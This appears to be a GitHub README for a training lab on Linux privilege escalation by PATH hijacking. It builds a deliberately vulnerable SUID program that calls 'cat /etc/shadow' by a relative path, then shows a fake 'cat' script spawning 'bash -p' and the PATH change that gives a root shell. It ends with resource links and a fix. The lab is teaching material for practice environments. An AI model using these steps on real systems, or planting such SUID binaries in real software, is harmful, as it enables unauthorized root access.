# linux-suid-path-hijacking-lab

🔥 Linux Privilege Escalation – SUID PATH Hijacking Lab
📌 Description

This repository demonstrates a Linux privilege escalation technique using PATH hijacking on a vulnerable SUID binary.

The lab is designed for educational purposes only and is intended to be run on a local virtual machine (Kali Linux) in a CTF / practice environment.

🧠 Vulnerability Overview

The vulnerability occurs when:

A program runs with the SUID bit enabled (root privileges)

It executes a command like cat without an absolute path

The command location is resolved using the user-controlled PATH environment variable

This allows an attacker to execute a malicious binary as root.

⚙️ Lab Requirements

Kali Linux (VMware / VirtualBox)

GCC compiler

Root access only for lab setup

A low-privilege user for exploitation

🧪 Lab Setup (Root – Preparation Only)
1️⃣ Create a vulnerable SUID program
#include <stdlib.h>

int main() {
    system("cat /etc/shadow");
    return 0;
}


Compile and enable SUID:

gcc check_suid.c -o /usr/bin/check_suid
chmod 4755 /usr/bin/check_suid

2️⃣ Create a low‑privilege user
useradd -m lowpriv
passwd lowpriv

🎯 Exploitation (Low‑Privilege User)
3️⃣ Create a malicious cat
cd /tmp
nano cat

#!/bin/bash
/bin/bash -p

chmod +x cat

4️⃣ Modify PATH
export PATH=/tmp:$PATH
which cat


Expected output:

/tmp/cat

5️⃣ Run the SUID binary
/usr/bin/check_suid


🎉 Result:

root@kali:/#



✅ Why This Works

The SUID binary runs as root

It calls cat without an absolute path

The system searches PATH

The attacker controls PATH

The malicious cat is executed as root


✅ resources
1. Blogs & Articles

GTFOBins – https://gtfobins.github.io

Comprehensive database of Unix binaries that can be exploited with SUID for privilege escalation.

Privilege Escalation Awesome Scripts & Guides – https://www.hackingarticles.in/linux-privilege-escalation/

Practical Linux privilege escalation techniques and labs.

Pentestmonkey Linux Privilege Escalation – http://pentestmonkey.net/cheat-sheet/linux-privilege-escalation

Cheatsheet for SUID, PATH, capabilities, and kernel exploits.

2. Online Labs / Practice Platforms

VulnHub – https://www.vulnhub.com

Free vulnerable VMs for practicing Linux privilege escalation.

TryHackMe – https://tryhackme.com

Labs specifically for Linux privilege escalation, including SUID + PATH attacks.

Hack The Box Academy – https://academy.hackthebox.eu

Beginner-friendly and advanced Linux privilege escalation exercises.

3. YouTube Channels

The Cyber Mentor – Practical labs on Linux and privilege escalation.

IppSec – Walkthroughs of Hack The Box machines, including SUID exploits.

4. Books

Linux Basics for Hackers – OccupyTheWeb

Beginner-friendly Linux, SUID, PATH, and privilege escalation.

Penetration Testing: A Hands-On Introduction to Hacking – Georgia Weidman

Full chapters on Linux privilege escalation and exploitation techniques.


## 📌 Security Recommendation
Avoid using relative paths inside SUID binaries.
Always use absolute paths (e.g. /usr/bin/cat).
